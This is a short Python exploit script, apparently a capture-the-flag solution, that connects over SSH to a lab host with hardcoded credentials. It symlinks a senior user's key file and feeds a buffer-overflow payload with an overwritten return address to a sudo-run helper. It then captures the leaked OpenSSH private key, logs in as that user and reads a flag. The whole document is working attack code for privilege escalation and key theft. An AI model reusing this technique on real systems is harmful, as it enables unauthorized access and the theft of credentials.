import paramiko
import sys
import re
import io

def connect_ssh(port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "ecorp.cyber.epitest.eu",
        port,
        "junior-dev",
        "1337_PAzZW0rd"
    )
    return client


def main():
    client = connect_ssh(int(sys.argv[1]))
    stdin, stdout, stderr = client.exec_command("ln -sf /home/junior-dev/.ssh/senior_ssh /home/junior-dev/.ssh/id_rsa.pub; sudo -u senior-dev ./read-pub-ssh")
    stdin.write(b'A'*152 + b'\x77\x11\x40\x00\x00\x00\x00\x00\n')
    stdin.flush()
    output = stdout.read()
    
    texte = output.decode('utf-8', errors='ignore')

    pattern = r"-----BEGIN OPENSSH PRIVATE KEY-----.+?-----END OPENSSH PRIVATE KEY-----"
    match = re.search(pattern, texte, re.DOTALL)
    if match:
        print("[+] clé ssh recupere")
        private_key_string = match.group(0)
        pkey = paramiko.Ed25519Key.from_private_key(io.StringIO(private_key_string))
        senior_client = paramiko.SSHClient()
        senior_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        senior_client.connect(
            "ecorp.cyber.epitest.eu",
            port=int(sys.argv[1]),
            username="senior-dev",
            pkey=pkey
        )
        s_stdin, s_stdout, s_stderr = senior_client.exec_command("cat todo.txt")
        result = s_stdout.read().decode('utf-8')
        match = re.search(r"EPI\{[^}]+\}", result)
        if (match):
            print(match.group(0))
        
        senior_client.close()

if __name__ == "__main__":
    main()